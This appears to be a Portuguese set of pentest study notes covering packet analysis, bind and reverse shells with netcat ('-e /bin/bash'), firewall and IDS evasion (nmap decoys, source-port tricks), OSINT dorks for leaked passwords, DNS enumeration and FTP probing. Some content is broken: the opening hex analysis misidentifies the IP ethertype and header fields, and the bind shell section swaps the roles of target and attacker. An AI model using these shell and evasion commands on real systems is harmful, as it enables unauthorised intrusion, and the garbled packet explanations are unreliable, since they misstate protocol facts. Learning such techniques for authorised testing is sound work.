a1 b2 c3 d4 e5 f6 11 22 33 44 55 66 77 88 99 aa  
bb cc dd ee ff 00 12 34 56 78 9a bc de f1 23 45  
67 89 ab cd ef 10 32 54 76 98 ba dc fe 01 23 45  
67 89 0a bc de f0 12 34 56 78 9a bc de f1 23 45  
67 89 ab cd ef 10 32 54 76 98 ba dc fe 01 23 45  
67 89 0a bc de f0 12 34 56 78 9a bc de f1 23 45
|----------------------------------------------|
```

## Analisando Bytes - Linha 1

Os primeiros 6 bytes são o MAC de destino, logo em seguida temos o MAC de origem e nos próximos 2 bytes temos o protocolo que no caso de 3a 8f indica protocolo IP.

```
d4 ab eb 4a c3 6f 66 4d 8e 9c b8 33 3a 8f 7d 2f
```

7d 2f (7 version, d IHL, 2f ToS, a1 b2 Total length)

- **Ethernet**: d4 ab eb 4a c3 6f 66 4d 8e 9c b8 33 3a 8f
- **IP**: 7d 2f a1 b2 c3 d4 e5 f6 11 22 33 44 55 66 77 88 99 aa bb cc
- **TCP**: dd ee ff 00 12 34 56 78 9a bc de f1 23 45 67 89 ab cd ef 10 32 54 76 98 ba dc fe 01 23 45 67 89
- **Payload**: 0a bc de f0 12 34 56 78 9a bc de f1 23 45

## Calculando o Byte das Flags TCP

0x18 (hexadecimal) - 24 em decimal

Para entender esse valor, precisamos entender que cada FLAG TCP tem um valor, conforme podemos ver abaixo:

```
URG   ACK   PSH   RST   SYN   FIN
 32    16    8     4     2     1
```

No exemplo abaixo temos as FLAGS ACK e PSH sinalizadas. Se olharmos o peso de cada uma delas, chegaremos ao valor de 24 (16+8):

```
ACK = 16
PSH = 8
16 + 8 = 24
```

# Python para Pentest

Uma das melhores linguagens de programação que já vi, talvez seja porque é minha primeira.

## Comandos do Sistema

### Módulo OS

Importa o módulo OS para poder usar comandos no terminal:

```python
import os
```

**Exemplo Prático:**
```python
#!/usr/bin/python3
import os
os.system("clear")
# Limpa a tela
```

### Módulo SYS

Importa o módulo SYS para trabalhar com o sistema:

```python
import sys
```

```python
print("Varrendo Host:", sys.argv[1], sys.argv[2], ...)
```

**Exemplo Prático:**
```python
#!/usr/bin/python3
import sys

print("Varrendo host", sys.argv[1], "na porta", sys.argv[2])
```

Utilizando os argumentos um e dois do terminal, onde 1 é o que o usuário digitar depois do comando para executar um script e 2 depois do primeiro, e assim vai.

**Sempre use:**
```python
#!/usr/bin/python3
```
Para que o terminal interprete corretamente.

# Bind Shell & Reverse Shell

## Bind Shell

Abrir a conexão da máquina alvo (abrindo uma porta no alvo) e conectar diretamente na porta do alvo que agora está aberta usando o meu PC (Base).

**Alvo:**
```bash
nc -vnlp port
```

**Base:**
```bash
nc.traditional -vn ip porta -e /bin/bash
```

## Reverse Shell

A conexão é aberta no Base (myPC), o alvo se conecta e envia a shell.

**Base:**
```bash
nc -vnlp port
```

**Alvo:**
```bash
nc.traditional -vn ip porta -e /bin/bash
```

# Vencendo Firewall

## Informações

- Acesso via SSH conectado à VPN
- IP: alvo
- Usuário: 0
- Senha: 0
- Local das regras do firewall: `/home/msfadmin/firewall/`

## Cenário 01 - Sem Firewall

1. Executar o limpa_rules.sh
- O que usar: **Bind Shell**

## Cenário 02 - Firewall Básico

- Executar o rules2.sh
- Acesso direto **NÃO** funciona mais
- O que usar: **Bind Shell**

Verificar portas abertas com o **Nmap**:

```bash
nmap -v -sT ip
``` 

```bash
PORT       STATE      SERVICE
22/tcp     open       ssh
53/tcp     open       domain
80/tcp     open       http
443/tcp    closed     https
```

Como podemos ver, o servidor retornou uma 443 closed. Sendo assim, ela pode ser aberta porque não tem serviço ativo nela usando **Bind Shell**.

## Cenário 03 - Firewall

- Executar rules3.sh
- Acesso direto **NÃO** funciona mais pois toda entrada está filtrada
- O que usar: **Reverse Shell**

## Cenário 04 - Falha nas Regras do FW

- Executar rules4.sh
- Acesso direto (Bind Shell) **NÃO** funciona
- Acesso reverso (Reverse Shell) **NÃO** funciona

### Bypass: Egress Firewall

- Criar uma forma de tentar estabelecer conexões de saída
- Ao encontrar uma porta válida, fazer o **Reverse Shell** usando ela
- Tentar abrir portas dentro do alvo. Aconselhável criar um script bash

```bash
nc -vnlp port
```

# Diferença entre NCAT & NETCAT

## NETCAT 

Ferramenta de rede clássica usada para criar conexões TCP ou UDP. É simples, leve e útil para testes de rede, transferência de arquivos e shell reverso. Porém, não oferece criptografia nem recursos avançados. Há várias versões, com manutenção limitada.

## NCAT

É uma versão moderna do Netcat, desenvolvida pela equipe do Nmap. Suporta conexões seguras com SSL/TLS, autenticação e IPv6. É mais seguro, possui mais funcionalidades e é mantido ativamente. Ideal para testes e uso em ambientes mais exigentes.

## Coleta de Informações

### Ferramentas / Sites

1. Hunter.io
2. Have i been pwned
3. Pastebin
4. Trello
5. Urlcrazy
6. Google Hacking
7. Archive | web.archive.org
8. TheHarvester

### Informações sobre Colaboradores

- Efetuar buscas na página do LinkedIn da empresa em busca de colaboradores
- Mapear pessoas envolvidas com tecnologia (Desenvolvedores, TI, Segurança)
- Pesquisar o perfil desses profissionais, tecnologias que dominam, GitHub, projetos etc.
- Pesquisar comportamentos nas redes sociais

### Hunter.io

- Buscar endereços de e-mail e verificar se já teve alguma senha vazada, e onde esses e-mails foram encontrados, identificar departamentos (marketing, TI...)

### Vazamentos de Dados

- Verificar se a senha foi vazada ou e-mail

**Ferramentas:**
1. Have i been pwned - https://haveibeenpwned.com/
2. Deepweb (não fui a fundo)

### Script de Busca de Vazamentos

- Karma | Não está disponível mais para download em 2025

### Pastebin

- Buscar no próprio site por dados relacionados ao alvo em questão

### Trello

- Coleta de informações no Trello pode ser compartilhado o mesmo projeto em rede aberta (público)

**Como usar:**
```bash
site:trello.com "url ou host ou algo relacionado ao alvo"
site:trello.com ".com.br" backup
site:trello.com "senhas"
```

### URL Crazy

- Pode gerar uma URL semelhante para usar em phishing ou engenharia social para obter dados
- Pode até encontrar URLs falsas que já estão sendo usadas

## Google Hacking

### Operadores de Correspondência e Localização de Termos

| Operador | Função                         | Exemplo                           |
|----------|--------------------------------|-----------------------------------|
| `"..."`  | Busca exata da frase           | `"teoria das cordas"`             |
| `*`      | Coringa (qualquer palavra)     | `"melhor * para estudar"`         |
| `OR` / `|` | Um termo ou outro            | `gatos OR cachorros`              |
| `-`      | Exclui termo                   | `carros -elétricos`               |

### Operadores por Domínio e Site

| Operador     | Função                                 | Exemplo                   |
|--------------|----------------------------------------|---------------------------|
| `site:`      | Busca dentro de um site específico     | `site:usp.br economia`    |
| `related:`   | Sites relacionados ao especificado     | `related:cnn.com`         |

### Operadores por Tipo de Conteúdo

| Operador     | Função                                 | Exemplo                         |
|--------------|----------------------------------------|---------------------------------|
| `filetype:` / `ext:` | Busca por tipo de arquivo      | `filetype:pdf currículo`        |
| `define:`    | Mostra definição de um termo           | `define:metacognição`           |
| `cache:`     | Mostra a versão em cache da página     | `cache:bbc.com`                 |

### Operadores por Local do Termo

| Operador       | Função                                  | Exemplo                          |
|----------------|-----------------------------------------|----------------------------------|
| `intitle:`     | Palavra no título da página             | `intitle:ciência`                |
| `allintitle:`  | Todas as palavras no título             | `allintitle:marketing digital`   |
| `inurl:`       | Palavra na URL                          | `inurl:blog tecnologia`          |
| `allinurl:`    | Todas as palavras na URL                | `allinurl:artigos saúde`         |
| `intext:`      | Palavra no corpo da página              | `intext:biotecnologia`           |
| `allintext:`   | Todas as palavras no corpo da página    | `allintext:política internacional`|

### Operador de Intervalo Numérico

| Operador | Função                         | Exemplo                    |
|----------|--------------------------------|----------------------------|
| `..`     | Intervalo de números (ano, preço) | `câmera $500..$1000`    |

### Tipos de Arquivos e Extensões

```text
php, asp, aspx, do, js, phps, txt, doc, docx, pdf, xls, xlsx, ppt, ovpn, sql, bak, old
```

### Títulos

```text
"index of" "login" "acesso restrito" "admin" "adm"
```

### Palavras-Chave

```text
"config", "senha", "senhas", "usuarios", "acesso", "ftp", "bkp", "backup", "dados"
```

### Exemplos de Busca Combinada

```text
site:gov.br intitle:"licitação pública" filetype:pdf
site:url intitle:"Admin"
site:url "index of" backup
site:url -www ext:php
```

## Bing Hacking

### Operadores de Busca do Bing

#### Operadores de Correspondência e Lógica

| Operador    | Função                         | Exemplo                            |
|-------------|--------------------------------|------------------------------------|
| `"..."`     | Busca exata da frase           | `"tecnologia sustentável"`         |
| `OR`        | Um termo ou outro              | `energia solar OR eólica`         |
| `AND`       | Ambos os termos                | `educação AND inovação`            |
| `NOT`       | Exclui termo                   | `nutrição NOT suplementos`         |
| `()`        | Agrupa termos ou lógicas       | `(viagem OR turismo) Brasil`       |

#### Operadores por Domínio e Site

| Operador  | Função                              | Exemplo                       |
|-----------|--------------------------------------|-------------------------------|
| `site:`   | Busca dentro de um site específico   | `site:bbc.com mudanças climáticas` |

#### Operadores por Tipo de Conteúdo

| Operador     | Função                                  | Exemplo                             |
|--------------|------------------------------------------|-------------------------------------|
| `filetype:`  | Busca por tipo de arquivo                | `filetype:docx planejamento estratégico` |
| `contains:`  | Busca páginas que contenham links para arquivos de tipo específico | `contains:pdf segurança digital` |

#### Operadores por Local do Termo

| Operador    | Função                         | Exemplo                         |
|-------------|--------------------------------|---------------------------------|
| `intitle:`  | Palavra no título              | `intitle:metaverso`            |
| `inurl:`    | Palavra na URL                 | `inurl:tecnologia`             |

### Observações Importantes

- Bing **não possui** equivalentes para os operadores `allintitle:`, `allinurl:`, `intext:`, `cache:` ou `related:` como o Google.
- O operador `contains:` é **exclusivo do Bing** e útil para encontrar páginas que **linkam para arquivos**

Exemplo:
```text
cibersegurança contains:pdf
```

## NDN - Non-Delivery Notification

- Enviar um e-mail para um e-mail do servidor não existente

**Exemplo:**
```text
A empresa tem como base @overmobile
Então os e-mails seriam junior@overmobile.com, maria@overmobile.com, marcelo@overmobile.com

De: seu email (falso)
Para: junior@overmobile.com
Assunto:
Texto: no-reply

Espere a resposta caso o servidor tenha NDN
```

## TheHarvester

- Ferramenta que abrange vários tipos de dorks em busca

**Funcionamento:**
```bash
python theHarvester.py -d url -l 100 -b google -f nome.html
```

## Metadados

1. Encontrar documentos da empresa na internet (Google Hacking / dorks)
2. Baixar os documentos (doc, docx, xls, xlsx, ppt, pptx, pdf)
3. Analisar metadados

Buscar por nomes de usuários, versões de software e sistema operacional.

### Analisando Metadados

#### Ferramenta

**Exiftool:**
```bash
exiftool (arquivo)
```

### Criando Script Automatizado

**Instalar Lynx:**
```bash
sudo apt install lynx
```

#### Buscando

**Busca normal:**
```bash
lynx url or search
```

**Busca com operadores:**
```bash
lynx --dump "https://google.com/search?&q=site:algo+ext:pdf"
```

**Explicação:**
- `--dump` exibe na tela ao invés de abrir o navegador Lynx
- `+` concatenar, juntar, espaço de busca normal ex: `novo algo`

#### Filtrar Buscas

**Usando `grep` para buscar por arquivos PDFs:**
```bash
lynx --dump "https://google.com/search?&q=site:algo+ext:pdf" | grep ".pdf"
```

**Usando `cut -d "="` para filtrar sites até o igual `=`:**
- `-f1` antes do sinal de "="
- `-f2` depois do sinal
```bash
lynx --dump "https://google.com/search?&q=site:algo+ext:pdf" | grep ".pdf" | cut -d "=" -f2
```

**Usando `egrep -v` para dizer quais palavras que não devem aparecer:**
```bash
lynx --dump "https://google.com/search?&q=site:algo+ext:pdf" | grep ".pdf" | cut -d "=" -f2 | egrep -v "site|google"
```

**Usando `sed 's/'` o que fazer no final do arquivo:**
- `$` falar que é no final do arquivo
- Utilizar pontos `.` para dizer até onde mostrar
- `//` para substituir por algo, ou deixar vazio por nada
```bash
lynx --dump "https://google.com/search?&q=site:algo+ext:pdf" | grep ".pdf" | cut -d "=" -f2 | egrep -v "site|google" | sed 's/...$//'
```

**Usando `for`:**
```bash
for url in $(cat file);do wget -q $url;done
```

## IANA

Responsável por coordenar alguns dos elementos-chaves para manter a internet operacional:

1. Gerenciamento de pacote dos root servers (Domain Names)
2. Coordenação de números IP e ASN (Autonomous System Numbers)

**Sites:**
- iana.org
- iana.org/domains/root/servers
- iana.org/numbers

### Netblock x ASN

- **Netblock (Bloco de rede):** um range ou conjunto de endereços IP
- **Autonomous System (Sistema Autônomo)**

**Exemplo:**
1. Se a empresa precisa de um range com 12 IPs ela pode comprar um netblock
2. Se a empresa precisa de centenas de endereços IPs ela pode comprar um ASN

### WHOIS

- Primeiro procurar no IANA WHOIS Service
- URL: https://www.iana.org/whois
- Lá procurar pela autoridade que está mostrando
- Colocar a URL do alvo
- Depois pegar o IP e colocar na IANA Service novamente e assim vai...

**Via terminal (mais fácil):**
```bash
whois url
```

**Mesma coisa com o endereço IP:**
```bash
whois ip
```

**Forçar onde perguntar:**
```bash
whois -h whois.iana.org url
```

### WHOIS em Python

```python
#!/usr/bin/python3

import socket, sys

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(("whois.iana.org", 43))
s.send((sys.argv[1] + "\r\n").encode())
resposta = s.recv(1024).split()
whois = resposta[19]
print(whois)

s1 = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s1.connect((whois,43))
s1.send((sys.argv[1] + "\r\n").encode())
resp = s1.recv(1024)
print(resp)
```

### RDAP

- RDAP registro.br
- RDAP Web Client

### Pesquisa por IP

**Descobrir o endereço IP correto:**

1. **host:**
```bash
host url
```

2. **Whois do terminal:**
```bash
whois ip
whois ip | grep "inetnum"
```

**Como contornar quando endereço não aparece ou endereço IP de outra empresa (ex: o host):**
- Buscar por subdomínios do mesmo alvo. Ex: vivo.com, vi.vivo.com, port.vivo.com...

## BGP - Border Gateway Protocol

**Sites úteis:**
- BGPView | bgpview.io
- BGP.HE.NET | bgp.he.net

## SHODAN

**Site:** shodan.io

### Operadores

| Operador    | Função                         | Exemplo                            |
|-------------|--------------------------------|------------------------------------|
| `hostname:` | Busca no site especificado     | `hostname:exemplo.com`             |
| `os:`       | Busca por sistema operacional  | `os:Windows`                       |
| `port:`     | Busca por porta                | `port:22`                          |
| `ip:`       | Busca por IP                   | `ip:192.168.1.1`                  |
| `net:`      | Busca por rede                 | `net:192.168.1.0/24`              |
| `country:`  | Busca por país                 | `country:BR`                       |
| `city:`     | Busca por cidade               | `city:São Paulo`                   |
| `geo:`      | Busca por geolocalização       | `geo:"-23.5505,-46.6333"`          |
| `org:`      | Busca por uma organização      | `org:"Google"`                     |
| `""`        | Busca por algum termo          | `"Apache"`                         |

**Metodologia:**
1. Começar a buscar por domínio, IP, bloco de IP
2. Depois usar os filtros para mapear serviços, protocolos e tudo o que foi possível encontrar
3. Continuar análise...

### SHODAN API

(Em desenvolvimento)

## CENSYS

**Site:** censys.io

## DNS - Domain Name System

### Registros

| REGISTROS | DESCRIÇÃO                                      |
|-----------|------------------------------------------------|
| `SOA`     | START OF AUTHORITY (RESPONSÁVEL PELO DOMÍNIO)  |
| `A`       | ENDEREÇO IPV4                                  |
| `AAAA`    | ENDEREÇO IPV6                                  |
| `NS`      | NAME SERVER (SERVIDORES DE NOMES)              |
| `CNAME`   | CANONICAL NAME (APELIDO/ALIAS)                 |
| `MX`      | MAIL EXCHANGE (SERVIDOR DE E-MAIL)             |
| `PTR`     | POINTER (MAPEIA IP PARA NOME)                  |
| `HINFO`   | HOST INFORMATION (INFORMAÇÕES DO HOST)         |
| `TXT`     | TEXT STRINGS (EXEMPLOS: SPF)                   |

### Consulta de DNS

**Utilitário - Host:**
```bash
host -t A url
host -t mx url
```

### Transferência de Zona

É a necessidade de ter dois arquivos: ns1.url & ns2.url. O que tiver no ns1 tem que também estar no ns2 para caso um dê pau o outro estar funcionando. Mas há casos que um está atualizado e o outro não, e é nessa hora que acontece uma transferência de zona - a necessidade de atualizar o arquivo que não está.

- `AXFR` é o tipo de consulta que força a transferência de zona
- A transferência funciona no protocolo `DNS` na porta `53`/`tcp`
- E as consultas DNS funcionam na porta `53`/`udp`

**Utilitário continua sendo o `Host`:**
```bash
host -l -a businesscorp.com.br ns1.businesscorp.com.br
```
*OBS: businesscorp.com.br é apenas uma URL qualquer, deve usar a do seu alvo*

### Criando Script

```bash
#!/bin/bash
for server in $(host -t ns $1 | cut -d " " -f 4);
do 
host -l -a $1 $server
done
```

### Brute Force DNS

**Pesquisa direta:**
```bash
for palavra in $(cat lista.txt);do host $palavra.url;done | grep -v "NXDOMAIN"
```

```bash
#!/bin/bash
for palavra in $(cat lista.txt);do
host $palavra.$1 | grep -v "NXDOMAIN"
done
```

**Pesquisa reversa:**
```bash
#!/bin/bash
for ip in $(seq 224 239);do
host -t ptr 35.53.3.$ip | grep -v "37-56-33" | cut -d " " -f 5
done
```

### SPF - Sender Policy Framework

Visa identificar quais servidores estão autorizados a enviar e-mails em nome do seu domínio.

**Exemplo:**
- Sem registro SPF = Vulnerável a falsificação de e-mail (Mail Spoofing)

```text
v=spf1 include:servidorpermitido.com ?all = suscetível (neutro)
v=spf1 include:servidorpermitido.com ~all = suscetível (é tratado como suspeito)
v=spf1 include:servidorpermitido.com -all = Configuração Recomendada
```

**Verificar o registro SPF:**
- Se não retorna nada o alvo é vulnerável
```bash
host -t txt url
```

### Subdomain Takeover

É onde um domínio aponta para um CNAME e o host está ativo. Até aí tudo bem. O problema ocorre quando um domínio aponta para um CNAME e o host está inativo ou desativado.

O Black Hat pode registrar o domínio desativo no nome dele, porque o domínio está desativado e disponível para registro. Ao mesmo tempo o domínio original passa a pertencer ao BH.

#### Vulnerabilidade

- O registro DNS está apontando para um serviço desativado
- Quando o endereço estiver disponível para registro teremos uma condição de vulnerabilidade

**Como detectar:**
```bash
host -t cname url
```
- Interessante criar um script de Brute Force para buscar por CNAMEs

**Endereço resolvido está ativo?**

| SIM            | NÃO                          |
|----------------|------------------------------|
|NÃO VULNERÁVEL  | É POSSÍVEL REGISTRAR         |
|                | SIM        | NÃO             |
|                | VULNERÁVEL | NÃO VULNERÁVEL  |

#### Criando Script - Subdomain Takeover

```bash
#!/bin/bash
for palavra in $(cat lista.txt);do
host $palavra.$1 | grep "alias for"
done
```

### Ferramentas DNS

#### DIG

```bash
dig -t ns url +short
```

**Transferência de zona:**
```bash
dig -t axfr url @ns1.url
```

#### DNSENUM

```bash
dnsenum -enum url
```

#### DNSRECON

```bash
dnsrecon -d url
```

#### FIERCE

```bash
fierce -dns url
```

## Coleta de Informações - Passiva

**Ferramentas úteis:**
- Virustotal - https://www.virustotal.com/gui/home/upload
- DNSdumpster - https://dnsdumpster.com/
- SecurityTrails - https://securitytrails.com/

### Certificados Digitais

O site que possui o certificado pode ser consultado por subdomínios usando os logs de geração do certificado.

**CRT.SH** - https://crt.sh/

## Coleta de Informações - WEB

**Objetivos:**
- Identificar o WebServer
- Identificar tecnologia
- Identificar diretórios
- Identificar arquivos
- Identificar possíveis controles e bloqueios
- Identificar métodos HTTP permitidos
- Identificar listagem de diretórios

Buscar na URL diretórios que possam ser prejudiciais:
- ex: url/admin, url/backup

- Identificar estrutura da página
- Analisar código fonte
- Analisar arquivos encontrados (JavaScript)

### Web Recon

**Técnicas:**
- Parsing HTML/JS
- Mirror Website

**Usar o `wget` para clonar a página inteira:**
```bash
wget -m url
wget -m -e robots=off url  # Ignora o arquivo robots.txt
```

**Robots.txt/Sitemap.xml:**
Buscar na URL por url/robots.txt ou url/sitemap.xml

**Brute Force - Ferramentas de diretórios:**

**DIRB:**
```bash
dirb url  # Local da wordlist: /usr/share/dirb/wordlists/
```

### Análise de Respostas HTTP

**Conectar com netcat na URL:**
```bash
HEAD / HTTP/1.0  # 2 enter
GET /index.php HTTP/1.0  # 2 enter
OPTIONS /teste HTTP/1.0  # Entender quais os métodos o servidor suporta
```

**Ao interagir com um webserver que tenha vários domínios, firewall etc. mandar um host:**
```bash
HEAD / HTTP/1.0  # 1 ENTER
Host:url  # 1 ENTER
```

### Bypass User-Agent

**Usando o curl para mudar/alterar o user agent:**
```bash
curl -v -H "User-Agent: algo" url
```

**Usando o curl para requisição HTTP - mais detalhes:**
```bash
curl -v url
```

**Trazer apenas o HEAD:**
```bash
curl -v --head url
```

**Buscar por determinado algo:**
```bash
curl -v --head url | grep "200"
```

**Formas melhores de usar CURL:**
```bash
curl -w "%{http_code}" url
curl -s -o /dev/null -w "%{http_code}" url
```

### Ferramentas Adicionais

- Burp Suite (Proxy)
- Whatsweb
- Wappalyzer
- Análise de extensões e ícones

### Análise de Erros e Banners

Colocar entradas inválidas na URL. Ex: exemplo.com.br/adjjeaas (qualquer coisa)
Pode retornar banner, web server e outros.

Em determinada seção fazer a mesma coisa e esperar o erro, caminho da aplicação etc.

### Mapear a Página

**Questões importantes:**
- Login?
- Cadastro? É possível cadastrar?
- Busca?
- Posts?
- Redirecionamento?
- Upload?
- Download?
- Erros?
- Banco de Dados?
- Envio de dados?

## Tracking the Route

### Rastreamento de Rota

**Objetivos:**
- Identificar a rota que os pacotes fazem até chegar no alvo
- Identificar possíveis filtros e bloqueios
- Identificar quais pacotes são aceitos

#### Usando PING para Tracking Route

```bash
ping url -c 1 -t 1
ping url -c 1 -t 2
```
E assim vai até chegar no final

#### Usando TRACEROUTE

```bash
traceroute url
```

**Aumentando o tempo de resposta:**
```bash
traceroute url -w 1  # 1seg
```

**Indicar quantos routes (roteadores):**
```bash
traceroute url -m 5
```

**A partir de qual salto deve mostrar:**
```bash
traceroute url -m 5 -f 15
```

**Mostrar ASN de cada route:**
```bash
traceroute url -A
```

O traceroute usa o protocolo UDP por padrão, mas isso pode ser bloqueado. Então deve mudar.

**Alterar protocolo - ICMP:**
```bash
traceroute url -n -I
```

**TCP:**
```bash
traceroute url -n -T
```

**Alterar a porta:**
```bash
traceroute url -n -T -p 443
```

## Firewall

### IPTABLES

**Acessar IP e ver se funciona normalmente:**

**Usando `nmap` no IP:**
```bash
nmap ip
```

**Ver regras do Firewall:**
```bash
iptables -nL
```

**Negar/Dropar serviço de entrada:**
```bash
iptables -P INPUT DROP
```

**Liberando regras:**
```bash
iptables -A INPUT -p tcp --dport 80 -j ACCEPT 
```

**Liberando portas para determinado IP:**
```bash
iptables -A INPUT -p tcp --dport 80 -s ip -j ACCEPT 
```

**Limpando regras:**
```bash
iptables -F
```

### PING SWEEP

Caso o IP não apareça, ele não necessariamente está morto e sim pode ter algo bloqueando.

**Descobrir hosts ativos:**
```bash
ping ip
```

**Varrer a rede por endereços IPs:**
```bash
for ip in $(seq 1 254);do ping 192.168.1.$ip -c 1;done | grep "64 bytes"
```

### NMAP

```bash
nmap -sn 192.168.1.1-239
nmap -sn 192.168.1.1/24
nmap -sS ip
```

**Half Open / Syn Scan - é menos barulhento:**
```bash
nmap -sS ip -p port
```

### ARP

- Pentest Interno
- Conectado em um ponto de rede (cabo ou wireless)

### Bypass in Firewall

Caso dê um nmap em um determinado IP e não for retornada nada, possivelmente esse IP tem um firewall bloqueando.

**Bypass - seria utilizar uma porta de origem, tráfego vindo.**
Possíveis portas: 53, 80, 443...

```bash
nmap -v -sS -Pn -g port ip
```

Com isso pode aparecer serviços que não estavam disponíveis.

**Descobrir o que está rodando usando o netcat:**
```bash
nc -vn ip port
nc -vn -p 53 ip port
```

`-p` do nc também é possível definir porta de origem.

Para ver "graficamente" o que está rodando pode-se usar nc direcionando uma saída para um arquivo HTML no servidor Apache local da sua máquina:

```bash
nc -vn -p 53 ip port > /var/www/html/recon.html
```

## IDS - Mecanismo de Defesa

**IDS:** Sistema que avisa ao servidor um suposto intruso.

### Como Funciona uma Regra de IDS

**Exemplo de Regra Simples:**
```bash
alert tcp any any -> 192.168.0.1 any (msg: "Port Scanning"; sid:1000001; rev:001;)
```

| Componente           | Valor             | Descrição                                         |
| -------------------- | ----------------- | ------------------------------------------------- |
| **Ação**             | `alert`           | Define que será gerado um alerta                  |
| **Protocolo**        | `tcp`             | Protocolo de transporte a ser analisado (TCP)     |
| **IP de Origem**     | `any`             | Aceita qualquer endereço de origem                |
| **Porta de Origem**  | `any`             | Aceita qualquer porta de origem                   |
| **Direção**          | `->`              | Define que o tráfego vai da origem para o destino |
| **IP de Destino**    | `192.168.0.1`     | Endereço IP alvo da regra                         |
| **Porta de Destino** | `any`             | Aceita qualquer porta de destino                  |
| **msg**              | `"Port Scanning"` | Mensagem que aparecerá no log do Snort            |
| **sid**              | `1000001`         | Identificador único da regra                      |
| **rev**              | `001`             | Número da revisão da regra                        |

**Usando o PING para mudar o hexadecimal:**
```bash
ping -c1 -p "65646464" ip
```
`-p ""` muda o que vai ser enviado nos dados. Ao mudar a sequência ele não detecta.

**IPS:** Sistema que toma uma ação no servidor contra o suposto intruso.

### Bypass IDS/IPS/FW

#### NMAP

Ao invés de fazer um scan que abrange todo o servidor, todas as portas. Como atacante deve ser mais furtivo.
Com nmap usar o `-sS`, e determinar um total de portas para scanear, por exemplo 10 portas. Também pode mudar o tempo de cada scan:

```bash
nmap -v -sS --top-ports=10 --open -T5
```

`-T` timing. De 0 a 5 onde 5 é o maior e o mais rápido, logo vai ser facilmente detectado.

**Como usar vários endereços IPs para tentar fazer um bypass e ao mesmo tempo, tentar não ser bloqueado:**
```bash
nmap -v -D ip,ip,ip -sS --top-ports=10 --open -Pn ip
```

Para evitar de ficar digitando IPs sem parar, o nmap tem a opção de RND (random), vários IPs aleatórios.
Com isso facilita a exploração e evita ser bloqueado/dropado de primeira:

```bash
nmap -v -D RND:20 -sS --top-ports=10 --open -Pn ip
```

### SCAPY

É uma ferramenta para manipulação de pacotes de forma interativa, usando o interpretador do Python.

**Manipulando pacotes com Scapy:**
```bash
>>> ls(IP)
```

**Montando o pacote IP, criando a variável `pIP`:**
```bash
>>> pIP = IP(dst="ip")
```

**Mostra informações sobre a variável:**
```bash
>>> pIP.show()
>>> pIP.summary()
```

**Montando o pacote TCP:**
```bash
>>> pTCP = TCP(dport=80, flags="S")
```

**Mudar a porta de origem TCP:**
```bash
>>> pTCP.sport=porta
```

**Juntando tudo em um mesmo pacote/encapsular:**
```bash
>>> pacote = pIP/pTCP
```

**Como enviar o pacote:**
```bash
>>> sr1(pacote)
```

Caso tenha feito alteração no pacote deve refazer novamente o pacote/encapsular.

**Jogando o sr1 para resposta:**
```bash
>>> resposta = sr1(pacote)
```

Pode-se trabalhar apenas um campo, caso queira apenas uma parte do pacote:
```bash
>>> resposta[IP].dst
>>> resposta[TCP].flags
```

Trabalhar com vários pacotes, com várias portas deve-se usar `sr` e não `sr1`:
```bash
>>> pTCP = TCP(dport=[80,443,8080])
```

E encapsula tudo de novo:
```bash
>>> pacote = pIP/pTCP
```

**Enviando:**
```bash
>>> sr(pacote)
```

**Jogar a resposta para uma variável que respondeu e para outra que não respondeu:**
```bash
>>> resp, noresp = sr(pacote)
>>> resp.summary()
```

**Escolher o que quer buscar, pacote 1, 2:**
```bash
>>> resp[1]
```

**Outros protocolos:**
```bash
>>> pacote = pIP/ICMP()
```

**Colocar payload:**
```bash
>>> pacote = pIP/ICMP()/"PYA"
```

### Port Scan com Scapy

**Script:**
```python
import sys
from scapy.all import *

conf.verb = 0

portas = [21,22,33,44]

# pIP = IP(dst="ip")
pIP = IP(dst=sys.argv[1])
# pTCP = TCP(dport=80,flags="S")
pTCP = TCP(dport=portas,flags="S")
pacote = pIP/pTCP
# resposta = sr1(pacote)
resp, noresp = sr(pacote)

for resposta in resp:
    porta = resposta[1][TCP].sport
    flag = resposta[1][TCP].flags
    if flag == "SA":
        print(f"Porta Aberta {porta}")

resp.show()
```

## Enumeração

### Qual a Importância

- Identificar detalhes do serviço em execução
- Coletar mais informações do host
- As informações complementares podem ajudar na fase de exploração
- A versão identificada pode ter uma vulnerabilidade conhecida (exploits públicos)
- Alguns serviços podem ser vulneráveis a ataques de força bruta

### Qual o Processo

- Identificar detalhes do serviço em execução
- Estudar o serviço/protocolo para entender o funcionamento
- Tentar interagir com o serviço/protocolo a fim de obter mais informações do host
- Identificar possíveis vulnerabilidades / vetores de ataque

### Exemplo

- O serviço/protocolo quando mal configurado permite obter mais informações do host
- O serviço/protocolo tem uma vulnerabilidade conhecida (pública)
- O serviço/protocolo é vulnerável a um ataque de força bruta (tentativa e erro)
- O serviço/protocolo tem uma vulnerabilidade desconhecida (0day)

## HTTP

### O que Buscar

1. Versões de Web Server (IIS, Apache, Nginx, etc.)
2. Tecnologias utilizadas (PHP, ASP, JSP, etc.)
3. Métodos aceitos (PUT, POST, DELETE, etc.)

### Como Fazer?

1. Portas comuns: 80, 8080, 81, 8081 (Podemos ter um servidor web rodando em qualquer porta)
2. Versões do protocolo: HTTP/1.0 | HTTP/1.1 (Usar o host:)
3. Requisições: GET | HEAD | OPTIONS
4. Utilitários: nc | curl | telnet

## HTTPS

Funciona na porta 443 por padrão.

Casos em que o nc não consegue estabelecer uma conexão com a porta.
Para resolver isso pode-se usar o OpenSSL:

```bash
openssl s_client -connect url:porta
```

E agora sim pode usar o HEAD, GET ou outros.

## Web Application Firewall

É possível identificar qual o firewall está rodando ou impedindo uma conexão a um determinado serviço/ambiente.

**Wafw00f:**
```bash
wafw00f url
```

## FTP - File Transfer Protocol

Para saber pode-se usar o `netcat` para estabelecer a conexão em uma determinada porta e assim ele retorna e isso dentro da rede, não em qualquer IP:

```bash
nc -vn ip port
```

Alguns servidores FTP têm o usuário anonymous como padrão.

### Como Fazer?

Usar o nc para estabelecer conexão ou o próprio utilitário FTP.

**NETCAT:**
```bash
nc -vn ip 21

USER anonymous
PASS anonymous
```

**FTP:**
```bash
ftp ip

user anonymous
pass anonymous
```

Caso conecte com essas credenciais, e não puder usar comandos como ls por conta do firewall deve ativar o modo passivo:

```bash
ftp ip

user anonymous
pass anonymous

passive ou pass (caso Linux)
```

### FTP - Script Python

```python
#!/usr/bin/python3
import socket

tcp = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
tcp.connect(("ip",port))

banner = tcp.recv(1024)
print(banner)

tcp.send("USER ftp\r\n".encode())
user = tcp.recv(1024)
print(user)

tcp.send("PASS ftp\r\n".encode())
pw = tcp.recv(1024)
print(pw)

